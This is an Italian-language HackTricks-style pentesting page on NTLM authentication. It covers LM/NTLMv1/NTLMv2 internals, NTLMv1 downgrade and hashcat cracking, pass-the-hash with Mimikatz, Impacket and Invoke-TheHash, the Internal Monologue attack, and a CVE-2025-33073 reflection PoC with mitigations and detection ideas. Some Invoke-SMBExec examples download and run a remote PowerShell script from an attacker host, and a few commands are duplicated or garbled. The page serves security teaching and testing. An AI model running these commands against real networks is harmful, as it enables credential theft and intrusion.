# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Negli ambienti in cui sono in uso **Windows XP e Server 2003** , vengono utilizzati gli hash LM (Lan Manager), sebbene sia ampiamente riconosciuto che possono essere compromessi facilmente. Un particolare hash LM, `AAD3B435B51404EEAAD3B435B51404EE`, indica che LM non è in uso e rappresenta l'hash di una stringa vuota.

Per impostazione predefinita, il protocollo di autenticazione **Kerberos** è il metodo principale utilizzato. NTLM (NT LAN Manager) interviene in circostanze specifiche: in assenza di Active Directory, quando il dominio non esiste, se Kerberos non funziona a causa di una configurazione errata oppure quando si tenta di stabilire connessioni usando un indirizzo IP anziché un nome host valido.

La presenza dell'intestazione **"NTLMSSP"** nei pacchetti di rete segnala un processo di autenticazione NTLM.

Il supporto dei protocolli di autenticazione LM, NTLMv1 e NTLMv2 è fornito da una DLL specifica situata in `%windir%\Windows\System32\msv1\_0.dll`.

**Punti chiave**:

- Gli hash LM sono vulnerabili e un hash LM vuoto (`AAD3B435B51404EEAAD3B435B51404EE`) ne indica il mancato utilizzo.
- Kerberos è il metodo di autenticazione predefinito; NTLM viene utilizzato solo in determinate condizioni.
- I pacchetti di autenticazione NTLM sono identificabili dall'intestazione "NTLMSSP".
- I protocolli LM, NTLMv1 e NTLMv2 sono supportati dal file di sistema `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 e NTLMv2

È possibile verificare e configurare quale protocollo verrà utilizzato:

### <span class="translation-source-anchor" id="gui"></span>Interfaccia grafica

Eseguire _secpol.msc_ -> Criteri locali -> Opzioni di sicurezza -> Sicurezza di rete: livello di autenticazione LAN Manager. Sono disponibili 6 livelli (da 0 a 5).

![LM, NTLMv1 e NTLMv2 - Interfaccia grafica: eseguire secpol.msc - Criteri locali - Opzioni di sicurezza - Sicurezza di rete: livello di autenticazione LAN Manager. Sono disponibili 6 livelli (da 0 a 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Registro di sistema

Questo imposterà il livello 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Valori possibili:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Schema di autenticazione di base del dominio NTLM

1. L'**utente** inserisce le proprie **credenziali**
2. Il computer client **invia una richiesta di autenticazione** inviando il **nome del dominio** e il **nome utente**
3. Il **server** invia la **sfida**
4. Il **client cifra** la **sfida** usando come chiave l’hash della password e la invia come risposta
5. Il **server invia** al **controller di dominio** il **nome del dominio, il nome utente, la sfida e la risposta**. Se **non è** configurato Active Directory o il nome di dominio coincide con quello del server, le credenziali vengono **verificate localmente**.
6. Il **controller di dominio verifica che sia tutto corretto** e invia le informazioni al server

Il **server** e il **controller di dominio** possono creare un **canale sicuro** tramite il server **Netlogon** , poiché il controller di dominio conosce la password del server (si trova nel database **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Schema di autenticazione NTLM locale

L’autenticazione è come quella descritta **in precedenza, ma** il **server** conosce l’**hash dell’utente** che tenta di autenticarsi, memorizzato nel file **SAM** . Quindi, invece di chiedere al controller di dominio, il **server verifica autonomamente** se l’utente può autenticarsi.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Sfida NTLMv1

La **lunghezza della sfida è di 8 byte** e la **risposta è lunga 24 byte** .

L’**hash NT (16 byte)** viene diviso in **3 parti da 7 byte ciascuna** (7B + 7B + (2B+0x00\*5)): l’**ultima parte viene riempita con zeri**. Quindi, la **sfida** viene **cifrata separatamente** con ciascuna parte e i byte cifrati **risultanti** vengono **concatenati**. Totale: 8B + 8B + 8B = 24 byte.

**Problemi**:

- Mancanza di **casualità**
- Le 3 parti possono essere **attaccate separatamente** per trovare l’hash NT
- **DES è violabile**
- La terza chiave è composta sempre da **5 zeri**.
- A **parità di sfida** , la **risposta** sarà sempre la **stessa**. Quindi, puoi inviare alla vittima come **sfida** la stringa "**1122334455667788**" e attaccare la risposta utilizzando **tabelle rainbow precalcolate**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Attacco NTLMv1

La delega non vincolata è meno comune negli ambienti moderni, ma un **servizio Print Spooler** raggiungibile può ancora essere sfruttato per indurre l’autenticazione verso un host di questo tipo.

Potresti sfruttare alcune credenziali/sessioni di cui disponi già in AD per **chiedere alla stampante di autenticarsi** verso un **host sotto il tuo controllo**. Quindi, usando `metasploit auxiliary/server/capture/smb` o `responder`, puoi **impostare la sfida di autenticazione su 1122334455667788**, acquisire il tentativo di autenticazione e, se è stato effettuato con **NTLMv1** , potrai **decifrarlo**.\
Se stai usando `responder`, puoi provare a **usare il flag `--lm`** per tentare di **retrocedere** l'**autenticazione**.\
_Nota: per questa tecnica, l'autenticazione deve essere eseguita usando NTLMv1 (NTLMv2 non è valido)._

Ricorda che la stampante userà l'account del computer durante l'autenticazione e che gli account dei computer usano **password lunghe e casuali** che **probabilmente non riuscirai a violare** con i comuni **dizionari**. Ma l'autenticazione **NTLMv1** **usa DES** ([maggiori informazioni qui](#ntlmv1-challenge)), quindi, usando servizi appositamente dedicati alla violazione di DES, potrai violarla (ad esempio, puoi usare [https://crack.sh/](https://crack.sh) o [https://ntlmv1.com/](https://ntlmv1.com)).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Attacco a NTLMv1 con hashcat

NTLMv1 può essere attaccato anche con [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), che converte i messaggi NTLMv1 acquisiti in formati adatti a Hashcat.<sup>[[1]](#references)</sup>

Il comando

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

produrrebbe il risultato seguente:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Crea un file con il contenuto seguente:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Esegui hashcat (è preferibile distribuirne l'esecuzione con uno strumento come hashtopolis), altrimenti ci vorranno diversi giorni.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

In questo caso sappiamo che la password è password, quindi per la dimostrazione faremo un piccolo trucco:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Ora dobbiamo usare hashcat-utilities per convertire le chiavi DES violate in parti dell'hash NTLM:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Infine, l'ultima parte:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Combinale:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Challenge NTLMv2

La **lunghezza della challenge è di 8 byte** e vengono inviate **2 risposte**: una è lunga **24 byte** e la lunghezza dell'**altra** è **variabile**.

**La prima risposta** viene creata cifrando con **HMAC_MD5** la **stringa** composta dal **client e dal dominio** e usando come **chiave** l'**hash MD4** dell'**hash NT**. Quindi, il **risultato** verrà usato come **chiave** per cifrare la **challenge** con **HMAC_MD5** . A questo si aggiungerà **una challenge client di 8 byte**. Totale: 24 B.

**La seconda risposta** viene creata usando **diversi valori** (una nuova challenge client, un **timestamp** per evitare gli **attacchi di replay**...)

Se hai un **PCAP contenente uno scambio di autenticazione riuscito**, estrai il dominio, il nome utente, la challenge del server e la risposta NTLMv2, formatta la cattura per Hashcat e usa la modalità `5600` per tentare di recuperare la password. La guida pratica archiviata conserva la procedura per estrarre i campi dei pacchetti, mentre gli esempi di Hashcat definiscono il formato attualmente accettato.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Passaggio dell’hash

**Una volta ottenuto l'hash della vittima**, puoi usarlo per **impersonarla** .\
Devi usare uno **strumento** che **esegua** l'**autenticazione NTLM usando** quell'**hash**, **oppure** puoi creare una nuova **sessionlogon** e **iniettare** quell'**hash** all'interno di **LSASS**, così, quando viene eseguita una qualsiasi **autenticazione NTLM**, verrà usato quell'**hash.** È questo che fa Mimikatz.

**Ricorda che puoi eseguire attacchi Pass-the-Hash anche usando account computer.**

### **Mimikatz**

**Deve essere eseguito come amministratore**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Avvia un processo con l'utente locale corrente, mentre LSASS associa le credenziali fornite al relativo accesso di rete in uscita. Puoi quindi accedere alle risorse di rete come l'utente fornito, analogamente a `runas /netonly`, senza conoscere la password in testo semplice.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash da Linux

Puoi ottenere l'esecuzione di codice su macchine Windows usando Pass-the-Hash da Linux.\
[**Scopri esempi pratici di esecuzione Pass-the-Hash con Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Strumenti Impacket compilati per Windows

Puoi scaricare[ qui i binari di Impacket per Windows](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (In questo caso devi specificare un comando; cmd.exe e powershell.exe non sono validi per ottenere una shell interattiva)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Esistono molti altri binari di Impacket...

### Invoke-TheHash

Puoi trovare qui gli script PowerShell: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Questa funzione combina le modalità precedenti. Puoi specificare **più host**, escludere determinati obiettivi e scegliere _SMBExec, WMIExec, SMBClient_ oppure _SMBEnum_. Se selezioni **SMBExec** o **WMIExec** senza un parametro _**Command**_ , viene solo verificato che tu disponga delle autorizzazioni sufficienti.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM: riutilizzo dell'hash](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Editor delle credenziali di Windows (WCE)

**Deve essere eseguito come amministratore**

Questo strumento fa la stessa cosa di mimikatz (modifica la memoria di LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Esecuzione remota manuale di Windows con nome utente e password


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Estrazione delle credenziali da un host Windows

Per ulteriori informazioni, consulta [**Furto delle credenziali di Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Attacco Internal Monologue

L'attacco Internal Monologue è una tecnica furtiva di estrazione delle credenziali che consente a un aggressore di recuperare gli hash NTLM dal computer di una vittima **senza interagire direttamente con il processo LSASS**. A differenza di Mimikatz, che legge gli hash direttamente dalla memoria e viene spesso bloccato dalle soluzioni di sicurezza degli endpoint o da Credential Guard, questo attacco sfrutta **chiamate locali al pacchetto di autenticazione NTLM (MSV1_0) tramite l'interfaccia Security Support Provider Interface (SSPI)**. L'aggressore per prima cosa **riduce il livello delle impostazioni NTLM** (ad es. LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic) per assicurarsi che NetNTLMv1 sia consentito. Quindi impersona i token utente esistenti ottenuti dai processi in esecuzione e attiva localmente l'autenticazione NTLM per generare risposte NetNTLMv1 usando una challenge nota.<sup>[[4]](#references)</sup>

Dopo aver acquisito queste risposte NetNTLMv1, l'aggressore può recuperare rapidamente gli hash NTLM originali usando **tabelle rainbow precalcolate**, consentendo ulteriori attacchi Pass-the-Hash per lo spostamento laterale. È importante notare che l'attacco Internal Monologue rimane furtivo perché non genera traffico di rete, non inietta codice né attiva dump diretti della memoria, risultando così più difficile da rilevare per i difensori rispetto a metodi tradizionali come Mimikatz.

Se NetNTLMv1 non è accettato a causa di criteri di sicurezza applicati, l'aggressore potrebbe non riuscire a recuperare una risposta NetNTLMv1.

Per gestire questo caso, lo strumento Internal Monologue è stato aggiornato: acquisisce dinamicamente un token del server usando `AcceptSecurityContext()` per poter comunque **acquisire risposte NetNTLMv2** se NetNTLMv1 non funziona. Sebbene NetNTLMv2 sia molto più difficile da violare, in casi limitati consente comunque attacchi relay o brute force offline.

La PoC si trova in **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>NTLM Relay e Responder

**Qui trovi una guida più dettagliata su come eseguire questi attacchi:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Analizzare le challenge NTLM da una cattura di rete

**Puoi usare** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>*Riflessione* NTLM e Kerberos tramite SPN serializzati (CVE-2025-33073)

Windows include diverse misure di mitigazione per impedire gli attacchi di *riflessione* , nei quali un'autenticazione NTLM (o Kerberos) originata da un host viene inoltrata di nuovo allo **stesso** host per ottenere i privilegi SYSTEM.  

Microsoft ha interrotto la maggior parte delle catene pubbliche con MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) e patch successive, tuttavia **CVE-2025-33073** dimostra che è ancora possibile aggirare le protezioni sfruttando il modo in cui il **client SMB tronca i nomi principali di servizio (SPN)** che contengono informazioni di destinazione *marshalizzate* (serializzate).<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>In breve: il bug
1. Un attaccante registra un **record DNS A** la cui etichetta codifica un SPN marshalizzato, ad es.
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. La vittima viene indotta ad autenticarsi presso quel nome host (PetitPotam, DFSCoerce e così via).
3. Quando il client SMB passa la stringa di destinazione `cifs/srv11UWhRCAAAAA…` a `lsasrv!LsapCheckMarshalledTargetInfo`, la chiamata a `CredUnmarshalTargetInfo` **rimuove** il blob serializzato, lasciando **`cifs/srv1`**.
4. A questo punto `msv1_0!SspIsTargetLocalhost` (o l'equivalente Kerberos) considera la destinazione *localhost* , perché la parte breve del nome host corrisponde al nome del computer (`SRV1`).
5. Di conseguenza, il server imposta `NTLMSSP_NEGOTIATE_LOCAL_CALL` e inietta nel contesto il **token di accesso SYSTEM di LSASS** (per Kerberos viene creata una chiave di sotto-sessione contrassegnata SYSTEM).
6. Trasmettere questa autenticazione con `ntlmrelayx.py` **oppure** `krbrelayx.py` garantisce pieni privilegi SYSTEM sullo stesso host.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>PoC rapida
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Patch e mitigazioni
* La patch KB per **CVE-2025-33073** aggiunge un controllo in `mrxsmb.sys::SmbCeCreateSrvCall` che blocca qualsiasi connessione SMB la cui destinazione contenga informazioni marshalizzate (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Imponi la **firma SMB** sulle destinazioni dei relay SMB. Per le altre destinazioni, verifica i requisiti di firma o Extended Protection propri del protocollo e il livello di patch; la sola firma SMB non determina se sia possibile un relay HTTPS WinRM.
* Monitora i record DNS simili a `*<base64>...*` e blocca i vettori di coercizione (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Idee per il rilevamento
* Acquisizioni di rete con `NTLMSSP_NEGOTIATE_LOCAL_CALL` in cui l'IP client ≠ IP server.
* Messaggi Kerberos AP-REQ contenenti una chiave di sotto-sessione e un principal client uguale al nome host.
* Accessi SYSTEM registrati negli eventi Windows 4624/4648, seguiti immediatamente da scritture SMB remote provenienti dallo stesso host.<sup>[[5]](#references)</sup>

Un nome DNS serializzato nelle informazioni di destinazione può anche indirizzare l'autenticazione forzata verso un attaccante, consentendo un **relay tra protocolli** verso un endpoint di registrazione Web AD CS. Si tratta di un esito distinto dalla riflessione sullo stesso host: le [condizioni di registrazione ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), i diritti di scrittura DNS, un percorso di coercizione e il livello di patch della destinazione devono essere valutati separatamente.

Per la variante di riflessione locale di **marzo 2026** , che sfrutta le **porte SMB arbitrarie** e il **riutilizzo delle connessioni TCP** per raggiungere `NT AUTHORITY\SYSTEM`, consulta:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti
- [1] [evilmog/ntlmv1-multi – Multitool NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Esempi di hash Hashcat – NetNTLMv2 (modalità 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – utilità PowerShell per il pass-the-hash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Attacco Internal Monologue: recuperare hash NTLM senza toccare LSASS](https://github.com/eladshamir/Internal-Monologue)
- [5] [La riflessione NTLM è morta, lunga vita alla riflessione NTLM!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Craccare un hash NTLMv2 – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
